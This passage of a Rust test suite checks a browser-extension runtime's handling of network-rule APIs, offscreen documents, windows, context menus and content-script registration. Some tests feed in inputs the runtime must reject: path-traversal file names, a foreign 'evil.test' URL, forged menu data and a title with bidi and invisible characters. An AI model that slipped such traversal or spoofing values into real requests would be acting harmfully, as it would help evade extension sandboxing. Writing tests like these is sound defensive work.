        let all: Vec<Out> = out.iter().cloned().chain(held).collect();
        assert!(!changed || posts(&out).iter().all(|(_, v)| v["id"] != 3), "the reply waits for the rules to be applied");
        (posts(&all).into_iter().find(|(_, v)| v["id"] == 3).unwrap().1, changed)
    };
    let scope = Scope::Every { except: Vec::new() };
    let filters = |router: &Router| -> Vec<String> {
        let list = router.dnr_rules(ID).unwrap().content_rules(&scope).unwrap();
        serde_json::from_str::<Vec<Value>>(&list).unwrap().iter().filter_map(|r| r["trigger"]["url-filter"].as_str().map(str::to_owned)).collect()
    };
    let block = |id: i64, filter: &str| json!({"id": id, "action": {"type": "block"}, "condition": {"urlFilter": filter, "resourceTypes": ["image"]}});

    assert_eq!(call(&mut router, "getEnabledRulesets", json!([])).0["result"], json!(["r"]));
    let (done, changed) = call(&mut router, "updateDynamicRules", json!([{"addRules": [block(7, "||dyn.test^")]}]));
    assert!(done["error"].is_null() && changed, "{done}");
    let (done, changed) = call(&mut router, "updateSessionRules", json!([{"addRules": [block(7, "||sess.test^")]}]));
    assert!(done["error"].is_null() && changed, "ids are unique per set: {done}");
    assert_eq!(filters(&router).iter().filter(|f| f.contains("dyn") || f.contains("sess") || f.contains("ads")).count(), 3);
    assert_eq!(call(&mut router, "getDynamicRules", json!([])).0["result"], json!([block(7, "||dyn.test^")]));
    assert_eq!(call(&mut router, "getSessionRules", json!([{"ruleIds": [8]}])).0["result"], json!([]));
    let (done, changed) = call(&mut router, "updateDynamicRules", json!([{"addRules": [block(7, "||dup.test^")]}]));
    assert!(done["error"].as_str().unwrap().contains("unique") && !changed);
    assert!(call(&mut router, "updateDynamicRules", json!([{"removeRuleIds": [7], "addRules": [block(7, "||dyn2.test^")]}])).0["error"].is_null());
    for bad in [
        json!({"id": 9, "action": {"type": "redirect", "redirect": {"url": "https://x.test/"}}}),
        json!({"id": 9, "priority": 2, "action": {"type": "block"}}),
        json!({"id": 9, "action": {"type": "modifyHeaders"}}),
        json!({"id": 9, "action": {"type": "allowAllRequests"}, "condition": {"resourceTypes": ["main_frame"]}}),
    ] {
        let (done, changed) = call(&mut router, "updateSessionRules", json!([{"addRules": [bad]}]));
        assert!(done["error"].is_string() && !changed, "{bad}");
    }
    let regexes: Vec<Value> = (100..=100 + shield::dnr::MAX_REGEX_RULES as i64)
        .map(|id| json!({"id": id, "action": {"type": "block"}, "condition": {"regexFilter": "^https://a"}}))
        .collect();
    assert!(call(&mut router, "updateDynamicRules", json!([{"addRules": regexes}])).0["error"].as_str().unwrap().contains("regexFilter"));
    assert!(call(&mut router, "updateDynamicRules", json!([{"extra": 1}])).0["error"].is_string());

    let (done, changed) = call(&mut router, "updateEnabledRulesets", json!([{"enableRulesetIds": ["more"], "disableRulesetIds": ["r"]}]));
    assert!(done["error"].is_null() && changed, "{done}");
    assert!(filters(&router).iter().any(|f| f.contains("more")) && !filters(&router).iter().any(|f| f.contains("ads")));
    assert_eq!(call(&mut router, "getEnabledRulesets", json!([])).0["result"], json!(["more"]));
    assert!(call(&mut router, "updateEnabledRulesets", json!([{"enableRulesetIds": ["nope"]}])).0["error"].is_string());
    let count = call(&mut router, "getAvailableStaticRuleCount", json!([])).0["result"].as_u64().unwrap();
    assert_eq!(count, shield::dnr::MAX_RULES as u64 - 1, "only the enabled static rules count");
    assert_eq!(call(&mut router, "isRegexSupported", json!([{"regex": "a|b"}])).0["result"], json!({"isSupported": false, "reason": "syntaxError"}));
    assert_eq!(call(&mut router, "isRegexSupported", json!([{"regex": "^https://a"}])).0["result"], json!({"isSupported": true}));

    let mut restarted = Router::new(profile);
    restarted.add(&package);
    restarted.load_dnr(ID, &store, "tree");
    let after = filters(&restarted);
    assert!(after.iter().any(|f| f.contains("dyn2")) && after.iter().any(|f| f.contains("more")), "dynamic rules and enabled rulesets come back: {after:?}");
    assert!(!after.iter().any(|f| f.contains("sess")), "session rules do not");
    let mut updated = Router::new(profile);
    updated.add(&package);
    updated.load_dnr(ID, &store, "other tree");
    let after = filters(&updated);
    assert!(
        after.iter().any(|f| f.contains("ads")) && !after.iter().any(|f| f.contains("more")),
        "a new version starts from its manifest's rulesets: {after:?}"
    );
    assert!(after.iter().any(|f| f.contains("dyn2")), "its dynamic rules stay");
    store.delete_extension(profile, ID).unwrap();
    assert!(store.extension_storage(profile, &Store::rules_key(ID)).unwrap().is_empty());
}

#[test]
fn stored_dynamic_rules_that_no_longer_fit_are_kept_until_a_call_makes_room() {
    let (_dir, package) = package(json!({}));
    let store = Store::open_in_memory().unwrap();
    let profile = store.create_profile("P", "SEED", false).unwrap().id;
    let stale = json!([{"id": 4, "action": {"type": "redirect", "redirect": {"url": "https://x.test/"}}}]);
    store.change_extension_storage(profile, &Store::rules_key(ID), &[("dynamic".to_owned(), Some(stale.to_string()))]).unwrap();
    let mut router = Router::new(profile);
    router.add(&package);
    router.load_dnr(ID, &store, "t");
    let tabs: [TabInfo; 0] = [];
    let env = Env { locked: &|_| false, tabs: &tabs, access: &granted, store: Some(&store), now: Instant::now() };
    let call = |router: &mut Router, call: &str, args: Value| {
        let message = json!({"id": 3, "call": format!("declarativeNetRequest.{call}"), "args": args}).to_string();
        let out = router.handle(&Sender { install_id: ID.into(), from: BACKGROUND, origin: None }, &message, &env);
        let held = out.iter().filter_map(|o| if let Out::RulesChanged(_, Some(reply)) = o { Some((**reply).clone()) } else { None });
        let all: Vec<Out> = out.iter().cloned().chain(held).collect();
        posts(&all).into_iter().find(|(_, v)| v["id"] == 3).unwrap().1
    };
    assert_eq!(call(&mut router, "getDynamicRules", json!([]))["result"], stale, "kept, though out of the list");
    assert!(router.dnr_rules(ID).unwrap().content_rules(&Scope::Every { except: Vec::new() }).is_some_and(|l| !l.contains("redirect")));
    let add = json!([{"addRules": [{"id": 5, "action": {"type": "block"}, "condition": {"urlFilter": "||x.test^"}}]}]);
    assert!(call(&mut router, "updateDynamicRules", add.clone())["error"].is_string(), "no addition until there is room");
    assert_eq!(call(&mut router, "getDynamicRules", json!([]))["result"], stale);
    assert!(call(&mut router, "updateDynamicRules", json!([{"removeRuleIds": [4]}]))["error"].is_null());
    assert!(call(&mut router, "updateDynamicRules", add)["error"].is_null());
}

#[test]
fn stored_rules_that_cannot_be_read_back_are_never_overwritten() {
    let (_dir, package) = package(json!({
        "declarative_net_request": {"rule_resources": [
            {"id": "r", "enabled": true, "path": "rules.json"}, {"id": "gone", "enabled": false, "path": "gone.json"}
        ]}
    }));
    let store = Store::open_in_memory().unwrap();
    let profile = store.create_profile("P", "SEED", false).unwrap().id;
    let enabled = json!({"tree": "t", "ids": ["r", "gone"]}).to_string();
    let stored = vec![("dynamic".to_owned(), "{not json".to_owned()), ("enabled".to_owned(), enabled)];
    let writes: Vec<(String, Option<String>)> = stored.iter().map(|(k, v)| (k.clone(), Some(v.clone()))).collect();
    store.change_extension_storage(profile, &Store::rules_key(ID), &writes).unwrap();
    let mut router = Router::new(profile);
    router.add(&package);
    router.load_dnr(ID, &store, "t");
    let tabs: [TabInfo; 0] = [];
    let env = Env { locked: &|_| false, tabs: &tabs, access: &granted, store: Some(&store), now: Instant::now() };
    let mut call = |call: &str, args: Value| {
        let message = json!({"id": 3, "call": format!("declarativeNetRequest.{call}"), "args": args}).to_string();
        let out = router.handle(&Sender { install_id: ID.into(), from: BACKGROUND, origin: None }, &message, &env);
        posts(&out).into_iter().find(|(_, v)| v["id"] == 3).unwrap().1
    };
    assert!(call("updateEnabledRulesets", json!([{"disableRulesetIds": ["r"]}]))["error"].is_string());
    let add = json!([{"addRules": [{"id": 5, "action": {"type": "block"}, "condition": {"urlFilter": "||x.test^"}}]}]);
    assert!(call("updateDynamicRules", add)["error"].is_string());
    let mut after = store.extension_storage(profile, &Store::rules_key(ID)).unwrap();
    after.sort();
    assert_eq!(after, stored, "both stored items are left as they were");
}

#[test]
fn an_install_whose_confirmed_permissions_lack_offscreen_or_network_rules_runs_without_them() {
    let old = InstalledExtension { permissions: "storage\n*://*.shop.test/*".into(), ..row("file", false) };
    let off = confirmed_switches(&old);
    assert!(!api_on(&off, "offscreen") && !api_on(&off, "declarativeNetRequest") && api_on(&off, "storage"));
    let confirmed = InstalledExtension { permissions: "declarativeNetRequestWithHostAccess\noffscreen".into(), ..old.clone() };
    let on = confirmed_switches(&confirmed);
    assert!(api_on(&on, "offscreen") && api_on(&on, "declarativeNetRequest"));
    let (_dir, mut package) = package(json!({"permissions": ["declarativeNetRequest", "offscreen"]}));
    package.switch_off(&off);
    assert!(
        package.manifest.dnr.is_none() && package.off.contains(&"offscreen") && package.rules.content_rules(&Scope::Every { except: Vec::new() }).is_none()
    );
    assert!(switches(&old).iter().all(|(api, _)| *api != "offscreen"), "settings offer no switch for what was never confirmed");
}

#[test]
fn windows_are_the_installs_own_open_pages_and_nothing_of_the_users() {
    let mut w = world(json!({"options_ui": {"page": "options.html"}}));
    let now = Instant::now();
    w.ready(now);
    assert_eq!(w.call("windows.getAll", json!([]), now)["result"], json!([]));
    for call in ["windows.getCurrent", "windows.getLastFocused"] {
        assert!(w.call(call, json!([]), now)["error"].is_string(), "{call}: no page, no window");
    }
    w.router.page_opened(ID, PageKind::Popup, now);
    let all = w.call("windows.getAll", json!([{"populate": true}]), now)["result"].clone();
    let id = all[0]["id"].clone();
    assert!(all.as_array().unwrap().len() == 1 && all[0]["tabs"] == json!([]) && all[0]["focused"] == false && all[0]["type"] == "popup", "{all}");
    assert_eq!(w.call("windows.get", json!([id]), now)["result"]["id"], id);
    assert_eq!(w.call("windows.getLastFocused", json!([{"populate": true}]), now)["result"]["tabs"], json!([]));
    assert!(w.call("windows.get", json!([1]), now)["error"].as_str().unwrap().contains("No window with id"), "a window of the user's is not listed");
    let popup = From::Page(PageKind::Popup);
    let current = posts(&w.send(popup, json!({"id": 9, "call": "windows.getCurrent", "args": []}), now));
    assert_eq!((current[0].1["result"]["id"].clone(), current[0].1["result"]["focused"].clone()), (id.clone(), json!(true)));

    let create = |w: &mut World, args: Value| {
        let out = w.send(BACKGROUND, json!({"id": 9, "call": "windows.create", "args": args}), now);
        (posts(&out).into_iter().find(|(_, v)| v["id"] == 9).unwrap().1, out.contains(&Out::OpenOptions(ID.into())))
    };
    for bad in [
        json!([]),
        json!([{"url": "popup.html"}]),
        json!([{"url": "https://evil.test/options.html"}]),
        json!([{"url": "options.html?x=1"}]),
        json!([{"url": "options.html", "tabId": 1}]),
        json!([{"url": "options.html", "type": "tab"}]),
    ] {
        let (done, opened) = create(&mut w, bad.clone());
        assert!(done["error"].is_string() && !opened, "{bad}");
    }
    let (done, opened) = create(&mut w, json!([{"url": "/options.html", "type": "popup"}]));
    assert!(done["error"].is_null() && opened, "{done}");

    let out = w.send(BACKGROUND, json!({"id": 9, "call": "windows.remove", "args": [id]}), now);
    assert!(out.contains(&Out::ClosePage(ID.into(), PageKind::Popup)));
    assert_eq!(w.call("windows.getAll", json!([]), now)["result"], json!([]));
    assert!(w.call("windows.remove", json!([id]), now)["error"].is_string());
    assert!(w.call("windows.update", json!([id, {}]), now)["error"].is_string());
    assert!(posts(&w.send(CONTENT, json!({"id": 1, "call": "windows.getAll", "args": []}), now))[0].1["error"].is_string(), "a content script has no windows");
}

#[test]
fn an_options_page_whose_name_is_percent_encoded_opens_as_a_window() {
    let mut w = world(json!({"options_ui": {"page": "options{1}.html"}}));
    let now = Instant::now();
    w.ready(now);
    for url in ["options{1}.html", "options%7B1%7D.html", "/options%7b1%7d.html"] {
        let out = w.send(BACKGROUND, json!({"id": 9, "call": "windows.create", "args": [{"url": url}]}), now);
        assert!(out.contains(&Out::OpenOptions(ID.into())), "{url}");
    }
    for url in ["options%7B1%7D.html%3Fx", "options%7B1%7D%2Ehtml/..", "%2e%2e/options%7B1%7D.html", "options%ZZ.html"] {
        let out = w.send(BACKGROUND, json!({"id": 9, "call": "windows.create", "args": [{"url": url}]}), now);
        assert!(!out.contains(&Out::OpenOptions(ID.into())), "{url}");
    }
}

#[test]
fn an_offscreen_document_is_one_hidden_package_page_that_only_messages() {
    let mut w = world(json!({"permissions": ["storage", "declarativeNetRequest", "offscreen"]}));
    let now = Instant::now();
    w.ready(now);
    let doc = json!({"url": "ui/other.html?x=1", "reasons": ["DOM_PARSER"], "justification": "Parses HTML"});
    assert_eq!(w.call("offscreen.hasDocument", json!([]), now)["result"], json!(false));
    assert!(w.call("offscreen.closeDocument", json!([]), now)["error"].is_string());
    for bad in [
        json!({"url": "missing.html", "reasons": ["TESTING"], "justification": "x"}),
        json!({"url": "https://evil.test/", "reasons": ["TESTING"], "justification": "x"}),
        json!({"url": "ui/other.html", "reasons": ["NOPE"], "justification": "x"}),
        json!({"url": "ui/other.html", "reasons": [], "justification": "x"}),
        json!({"url": "ui/other.html", "reasons": ["TESTING"]}),
        json!({"url": "ui/other.html", "reasons": ["TESTING"], "justification": "x", "extra": 1}),
    ] {
        assert!(w.call("offscreen.createDocument", json!([bad.clone()]), now)["error"].is_string(), "{bad}");
    }
    let out = w.send(BACKGROUND, json!({"id": 9, "call": "offscreen.createDocument", "args": [doc.clone()]}), now);
    assert_eq!(out, [Out::StartOffscreen(ID.into())], "the call waits for the page");
    assert_eq!(w.router.offscreen_path(ID), Some("ui/other.html?x=1"));
    assert!(w.call("offscreen.createDocument", json!([doc]), now)["error"].as_str().unwrap().contains("single"));
    assert_eq!(w.call("offscreen.hasDocument", json!([]), now)["result"], json!(true));
    w.router.page_opened(ID, PageKind::Offscreen, now);
    let page = From::Page(PageKind::Offscreen);
    let heard = posts(&w.send(page, json!({"id": null, "call": "ready", "args": []}), now));
    assert_eq!((heard[0].0, heard[0].1["id"].clone(), heard[0].1["error"].clone()), (Target::Page(PageKind::Background), json!(9), Value::Null));
    let blocked = |w: &mut World, call: &str, args: Value| posts(&w.send(page, json!({"id": 4, "call": call, "args": args}), now))[0].1["error"].is_string();
    for call in ["storage.local.get", "tabs.query", "windows.getAll", "offscreen.closeDocument", "scripting.executeScript", "alarms.getAll"] {
        assert!(blocked(&mut w, call, json!([])), "{call}");
    }
    assert!(blocked(&mut w, "port.open", json!([-1, "tabs", "x", 1])));
    let sent = w.send(BACKGROUND, json!({"id": 5, "call": "runtime.sendMessage", "args": ["hello"]}), now);
    assert!(
        posts(&sent).iter().any(|(to, v)| *to == Target::Page(PageKind::Offscreen) && v["event"] == "runtime.onMessage"),
        "the background reaches the document"
    );
    let out = w.send(BACKGROUND, json!({"id": 6, "call": "offscreen.closeDocument", "args": []}), now);
    assert!(out.contains(&Out::ClosePage(ID.into(), PageKind::Offscreen)));
    assert_eq!(w.router.offscreen_path(ID), None);
}

#[test]
fn an_offscreen_document_takes_the_absolute_address_get_url_gives() {
    let mut w = world(json!({"permissions": ["declarativeNetRequest", "offscreen"]}));
    let now = Instant::now();
    w.ready(now);
    let doc = |url: String| json!([{"url": url, "reasons": ["TESTING"], "justification": "x"}]);
    for bad in ["tarn-extension://another/ui/other.html".to_owned(), format!("tarn-extension://{}/missing.html", w.package.origin_id)] {
        assert!(w.call("offscreen.createDocument", doc(bad.clone()), now)["error"].is_string(), "{bad}");
    }
    let own = format!("tarn-extension://{}/ui/other.html?x=1#y", w.package.origin_id);
    assert_eq!(w.send(BACKGROUND, json!({"id": 9, "call": "offscreen.createDocument", "args": doc(own)}), now), [Out::StartOffscreen(ID.into())]);
    assert_eq!(w.router.offscreen_path(ID), Some("ui/other.html?x=1#y"));
}

#[test]
fn an_offscreen_document_that_never_loads_fails_its_call_and_is_dropped() {
    let mut w = world(json!({"permissions": ["declarativeNetRequest", "offscreen"]}));
    let now = Instant::now();
    w.ready(now);
    let doc = json!({"url": "ui/other.html", "reasons": ["TESTING"], "justification": "x"});
    w.send(BACKGROUND, json!({"id": 9, "call": "offscreen.createDocument", "args": [doc]}), now);
    let tabs: [TabInfo; 0] = [];
    let env = Env { locked: &|_| false, tabs: &tabs, access: &granted, store: None, now: now + REPLY_TIMEOUT };
    let out = w.router.tick(&env);
    assert!(out.contains(&Out::ClosePage(ID.into(), PageKind::Offscreen)));
    assert!(posts(&out).iter().any(|(_, v)| v["id"] == 9 && v["error"].is_string()));
    assert_eq!(w.router.offscreen_path(ID), None);
    let switched_off = set_api("", "offscreen", false);
    w.package.switch_off(&switched_off);
    w.router.add(&w.package);
    assert!(w.call("offscreen.hasDocument", json!([]), now)["error"].as_str().unwrap().contains("switched off"));
}

#[test]
fn declarative_net_request_needs_the_permission_and_its_switch() {
    let mut w = world(json!({"permissions": ["storage"], "declarative_net_request": null}));
    let now = Instant::now();
    w.ready(now);
    assert!(w.call("declarativeNetRequest.getDynamicRules", json!([]), now)["error"].is_string());
    let (_dir, mut with) = package(json!({}));
    assert!(with.bootstrap(true).contains("\"dnr\":true") && with.bootstrap(true).contains("\"dnrLimits\":[30000,1000,5]"));
    with.switch_off(&set_api("", "declarativeNetRequest", false));
    assert!(with.bootstrap(true).contains("\"dnr\":false"));
    assert!(with.manifest.dnr.is_none() && with.manifest.rulesets.is_empty());
}

impl World {
    /// The background page started and ready; returns what it heard once ready.
    fn ready(&mut self, now: Instant) -> Vec<(Target, Value)> {
        self.router.page_opened(ID, PageKind::Background, now);
        posts(&self.send(BACKGROUND, json!({"id": null, "call": "ready", "args": []}), now))
    }

    fn call(&mut self, call: &str, args: Value, now: Instant) -> Value {
        let out = posts(&self.send(BACKGROUND, json!({"id": 9, "call": call, "args": args}), now));
        out.into_iter().find(|(_, v)| v["id"] == 9).map_or(Value::Null, |(_, v)| v)
    }
}

#[test]
fn context_menu_items_show_only_on_granted_pages_and_clicks_reach_the_background() {
    use super::router::{MAX_MENU_ITEMS, MenuContext, MenuKind};
    let mut w = world(json!({"permissions": ["declarativeNetRequest", "contextMenus"]}));
    let now = Instant::now();
    w.ready(now);
    assert_eq!(w.call("contextMenus.create", json!([{"id": "look", "title": "Look up %s", "contexts": ["selection"]}]), now)["result"], "look");
    assert_eq!(w.call("contextMenus.create", json!([{"id": 7, "title": "Page"}]), now)["result"], 7);
    assert!(w.call("contextMenus.create", json!([{"id": "sub", "parentId": 7, "title": "Sub", "type": "checkbox"}]), now)["error"].is_null());
    for bad in [
        json!({"id": "look", "title": "Again"}),
        json!({"id": "x", "parentId": "none", "title": "X"}),
        json!({"id": "x", "title": "X", "onclick": 1}),
        json!({"id": "x"}),
        json!({"id": "x", "title": "X", "contexts": ["tab"]}),
        json!({"id": "x", "title": "X", "documentUrlPatterns": ["file:///*"]}),
    ] {
        assert!(w.call("contextMenus.create", json!([bad]), now)["error"].is_string(), "{bad}");
    }
    let tabs = w.tabs.clone();
    let env = Env { locked: &|_| false, tabs: &tabs, access: &granted, store: None, now };
    let selected = MenuContext { page: Some(url("https://www.shop.test/cart")), selection: Some("green tea".into()), ..MenuContext::default() };
    let menu = w.router.menu(&selected, &env);
    assert_eq!(menu.len(), 1);
    assert_eq!((menu[0].2.len(), menu[0].2[0].id.as_str(), menu[0].2[0].title.as_str()), (1, "look", "Look up green tea"));
    let page = MenuContext { page: Some(url("https://www.shop.test/cart")), ..MenuContext::default() };
    let entries = &w.router.menu(&page, &env)[0].2;
    assert_eq!(entries.iter().map(|e| (e.id.as_str(), e.depth, e.kind)).collect::<Vec<_>>(), [("7", 0, MenuKind::Normal), ("sub", 1, MenuKind::Checkbox)]);
    assert!(w.router.menu(&MenuContext { page: Some(url("https://bank.test/")), ..MenuContext::default() }, &env).is_empty(), "an ungranted page shows none");
    let locked = Env { locked: &|_| true, ..env };
    assert!(w.router.menu(&page, &locked).is_empty(), "a Lockdown page shows none");
    let out = posts(&w.router.menu_clicked(ID, "sub", &page, &tabs[0], &env));
    let (to, event) = &out[0];
    assert_eq!(*to, Target::Page(PageKind::Background));
    assert_eq!(event["event"], "contextMenus.onClicked");
    assert_eq!(event["args"][0]["menuItemId"], "sub");
    assert_eq!(event["args"][0]["parentMenuItemId"], 7);
    assert_eq!((event["args"][0]["checked"].as_bool(), event["args"][0]["wasChecked"].as_bool()), (Some(true), Some(false)));
    assert_eq!(event["args"][1]["url"], "https://www.shop.test/cart");
    assert!(w.router.menu_clicked(ID, "look", &page, &tabs[0], &env).is_empty(), "an entry not shown there cannot be clicked");
    assert!(w.router.menu_clicked(ID, "sub", &page, &tabs[1], &Env { access: &|_, _| Access::Denied, ..env }).is_empty());
    assert!(w.call("contextMenus.remove", json!([7]), now)["error"].is_null());
    assert!(w.call("contextMenus.update", json!(["sub", {"title": "S"}]), now)["error"].is_string(), "removing a parent removes its children");
    for n in 0..MAX_MENU_ITEMS {
        w.call("contextMenus.create", json!([{"id": n + 100, "title": "n"}]), now);
    }
    assert!(w.call("contextMenus.create", json!([{"id": "over", "title": "n"}]), now)["error"].is_string());
    assert!(w.call("contextMenus.removeAll", json!([]), now)["error"].is_null());
    assert!(w.router.menu(&page, &env).is_empty());
}

#[test]
fn a_tab_keeps_a_page_menu_that_lists_what_the_router_lists_on_its_own_origin_only() {
    use super::router::{MenuContext, PageMenu};
    let mut w = world(json!({"permissions": ["declarativeNetRequest", "contextMenus"]}));
    let now = Instant::now();
    w.ready(now);
    let title = "Pa\u{202E}ge\u{200B}\u{00AD}\u{FE0F} %s";
    w.call("contextMenus.create", json!([{"id": "p", "title": title, "contexts": ["all"], "targetUrlPatterns": ["https://*.shop.test/*"]}]), now);
    w.call("contextMenus.create", json!([{"id": 2, "parentId": "p", "title": "Mode", "type": "radio", "checked": true, "contexts": ["all"]}]), now);
    let tabs = w.tabs.clone();
    let env = Env { locked: &|_| false, tabs: &tabs, access: &granted, store: None, now };
    let page = url("https://www.shop.test/cart");
    let kept = PageMenu::from_json(&w.router.page_menu(&page, &env).to_json());
    assert_eq!(kept, w.router.page_menu(&page, &env), "the prop carries the list unchanged");
    let at = MenuContext {
        page: Some(url("https://www.shop.test/other")),
        link: Some(url("https://a.shop.test/x")),
        selection: Some("tea".into()),
        ..MenuContext::default()
    };
    let groups = kept.entries(&at);
    assert_eq!(groups, w.router.menu(&at, &env));
    assert_eq!(
        groups[0].2.iter().map(|e| (e.title.as_str(), e.depth, e.checked)).collect::<Vec<_>>(),
        [("Page tea", 0, false), ("Mode", 1, true)],
        "no bidi, invisible or control characters"
    );
    assert!(kept.entries(&MenuContext { link: Some(url("https://bank.test/")), ..at.clone() }).is_empty(), "targetUrlPatterns");
    assert!(kept.entries(&MenuContext { page: Some(url("https://bank.test/")), ..at.clone() }).is_empty(), "another origin than it was made for");
    assert!(w.router.page_menu(&url("https://bank.test/"), &env).to_json().is_null(), "an ungranted page keeps nothing");
    assert!(w.router.page_menu(&page, &Env { locked: &|_| true, ..env }).to_json().is_null(), "nor a page at Lockdown");
    let forged = json!({"page": "https://www.shop.test/", "installs": [{"id": ID, "title": "T", "items": [{"id": "x", "title": "X", "documentUrlPatterns": ["file:///*"]}, {"id": "y", "title": "Y", "contexts": ["link"]}, {"id": "y", "parentId": "y", "title": "Again", "contexts": ["link"]}]}]});
    assert_eq!(
        PageMenu::from_json(&forged).entries(&at)[0].2.iter().map(|e| e.id.as_str()).collect::<Vec<_>>(),
        ["y"],
        "each item is checked again, a repeated id dropped"
    );
}

#[test]
fn commands_list_their_keys_and_reach_the_background() {
    let mut w = world(json!({"commands": {"toggle": {"suggested_key": {"default": "Alt+Shift+D"}, "description": "Toggle"}, "_execute_action": {}}}));
    let now = Instant::now();
    w.ready(now);
    let all = w.call("commands.getAll", json!([]), now)["result"].clone();
    let toggle = all.as_array().unwrap().iter().find(|c| c["name"] == "toggle").unwrap().clone();
    assert_eq!(toggle["description"], "Toggle");
    assert!(toggle["shortcut"].as_str().is_some_and(|s| s.ends_with('D')));
    let tabs = w.tabs.clone();
    let env = Env { locked: &|_| false, tabs: &tabs, access: &granted, store: None, now };
    let out = posts(&w.router.command(ID, "toggle", Some(&tabs[1]), &env));
    assert_eq!(out[0].1["event"], "commands.onCommand");
    assert_eq!(out[0].1["args"][0], "toggle");
    assert!(out[0].1["args"][1].get("url").is_none(), "an ungranted tab is listed without its address");
    assert!(w.router.command(ID, "_execute_action", None, &env).is_empty(), "the shell clicks the action itself");
    assert!(w.router.command(ID, "other", None, &env).is_empty());
    assert!(posts(&w.send(CONTENT, json!({"id": 1, "call": "commands.getAll", "args": []}), now))[0].1["error"].is_string());
}

#[test]
fn registered_content_scripts_run_where_granted_from_the_next_document() {
    let (_dir, mut package) = package(json!({"permissions": ["declarativeNetRequest", "scripting"]}));
    let store = Store::open_in_memory().unwrap();
    let mut router = Router::new(store.create_profile("P", "SEED", false).unwrap().id);
    router.add(&package);
    let tabs = [TabInfo { id: 1, url: Some(url("https://www.shop.test/")), shown: true, ..TabInfo::default() }];
    let env = Env { locked: &|_| false, tabs: &tabs, access: &granted, store: Some(&store), now: Instant::now() };
    let call = |router: &mut Router, call: &str, args: Value| {
        let out =
            router.handle(&Sender { install_id: ID.into(), from: BACKGROUND, origin: None }, &json!({"id": 3, "call": call, "args": args}).to_string(), &env);
        let changed = out.contains(&Out::ScriptsChanged(ID.into()));
        (posts(&out).into_iter().find(|(_, v)| v["id"] == 3).unwrap().1, changed)
    };
    let script = json!([{"id": "news", "matches": ["*://*.news.test/*"], "js": ["f.js"], "css": ["c.css"], "runAt": "document_start", "allFrames": true}]);
    let (done, changed) = call(&mut router, "scripting.registerContentScripts", json!([script.clone()]));
    assert!(done["error"].is_null() && changed, "{done}");
    assert!(call(&mut router, "scripting.registerContentScripts", json!([script])).0["error"].is_string(), "a duplicate id is refused");
    for bad in [
        json!([{"id": "_x", "matches": ["*://*/*"], "js": ["f.js"]}]),
        json!([{"id": "x", "matches": ["*://*/*"], "js": ["../f.js"]}]),
        json!([{"id": "x", "matches": ["*://*/*"], "js": ["missing.js"]}]),
        json!([{"id": "x", "matches": ["*://*/*"], "js": ["f.js"], "world": "USER_SCRIPT"}]),
        json!([{"id": "x", "matches": [], "js": ["f.js"]}]),
    ] {
        assert!(call(&mut router, "scripting.registerContentScripts", json!([bad.clone()])).0["error"].is_string(), "{bad}");
    }
    let (listed, _) = call(&mut router, "scripting.getRegisteredContentScripts", json!([{}]));
    assert_eq!(listed["result"][0]["id"], "news");
    assert_eq!(listed["result"][0]["runAt"], "document_start");
    package.set_registered(router.registered(ID));
    assert_eq!(package.scripts.scripts.len(), 3);
    assert_eq!(package.scripts.scripts[2].js, ["window.f = 1;"]);
    let nav = |u: &str| (url(u), url(u));
    let (frame, top) = nav("https://a.news.test/x");
    let news = frame_decision(&package, &NORMAL, &FrameNav { url: &frame, top: &top, main_frame: true }, |_| Access::Granted);
    assert_eq!(news.run, [2], "the registered script runs where its matches and a grant meet");
    let other = json!([[{"id": "other", "matches": ["*://*.other.test/*"], "js": ["f.js"]}]]);
    assert!(call(&mut router, "scripting.registerContentScripts", other).0["error"].is_null());
    package.set_registered(router.registered(ID));
    assert!(!package.manifest.wants_host("x.other.test"), "registering widens no site the install may be granted");
    assert!(call(&mut router, "scripting.unregisterContentScripts", json!([{"ids": ["other"]}])).0["error"].is_null());
    let none = frame_decision(&package, &NORMAL, &FrameNav { url: &frame, top: &top, main_frame: true }, |_| Access::Denied);
    assert!(none.run.is_empty());
    let (gone, changed) = call(&mut router, "scripting.unregisterContentScripts", json!([{"ids": ["news"]}]));
    assert!(gone["error"].is_null() && changed);
    package.set_registered(router.registered(ID));
    assert_eq!(package.scripts.scripts.len(), 2);
}

#[test]
fn switched_off_scripting_menus_and_commands_are_missing() {
    let (_dir, mut package) = package(json!({"permissions": ["declarativeNetRequest", "scripting", "contextMenus"], "commands": {"toggle": {}}}));
    let switches = ["scripting", "contextMenus", "commands"].iter().fold(String::new(), |s, api| set_api(&s, api, false));
    package.switch_off(&switches);
    assert!(!package.manifest.scripting && !package.manifest.context_menus && package.manifest.commands.is_empty());
    assert!(package.scripts.bootstrap.contains(r#""scripting":false"#) && package.scripts.bootstrap.contains(r#""contextMenus":false"#));
    let mut w = world(json!({"permissions": ["declarativeNetRequest", "scripting", "contextMenus"], "commands": {"toggle": {}}}));
    let now = Instant::now();
    w.ready(now);
    assert!(w.call("contextMenus.create", json!([{"id": "a", "title": "A"}]), now)["error"].is_null(), "on, the call is answered");
    w.package.switch_off(&switches);
    w.router.add(&w.package);
    assert!(w.call("contextMenus.create", json!([{"id": "b", "title": "B"}]), now)["error"].is_string());
    assert!(w.call("scripting.getRegisteredContentScripts", json!([{}]), now)["error"].is_string());
    assert!(w.call("scripting.executeScript", json!([{"target": {"tabId": 1}, "files": ["f.js"]}]), now)["error"].is_string());
    assert_eq!(w.call("commands.getAll", json!([]), now)["result"], json!([]));
}

const SWITCHED: &[&str] = &["webNavigation", "notifications", "sidePanel", "cookies", "downloads", "identity"];

fn switched_world() -> World {
    let mut permissions = vec!["declarativeNetRequest"];
    permissions.extend(SWITCHED);
    world(json!({"permissions": permissions, "side_panel": {"default_path": "popup.html"}}))
}

fn all_on(w: &mut World) {
    let on = SWITCHED.iter().fold(String::new(), |s, a| set_api(&s, a, true));
    w.package.switch_off(&on);
    w.router.add(&w.package);
}

#[test]
fn newer_apis_start_in_their_default_and_fail_like_a_missing_permission_when_off() {
    let mut w = switched_world();
    let (apis, _) = w.package.manifest.consent();
    assert!(SWITCHED.iter().all(|a| apis.iter().any(|b| b == a)), "the install prompt lists each: {apis:?}");
    let shown: Vec<String> = SWITCHED.iter().map(|a| starting(a)).collect();
    assert_eq!(shown, ["webNavigation (off)", "notifications (on)", "sidePanel (on)", "cookies (off)", "downloads (off)", "identity (off)"]);
    w.package.switch_off("");
    assert_eq!(w.package.off, ["webNavigation", "cookies", "downloads", "identity"]);
    assert!(
        w.package.bootstrap(true).contains(r#""apis":["webNavigation","notifications","sidePanel","cookies","downloads","identity"]"#),
        "the namespaces stay"
    );
    w.router.add(&w.package);
    let now = Instant::now();
    w.ready(now);
    let calls = [
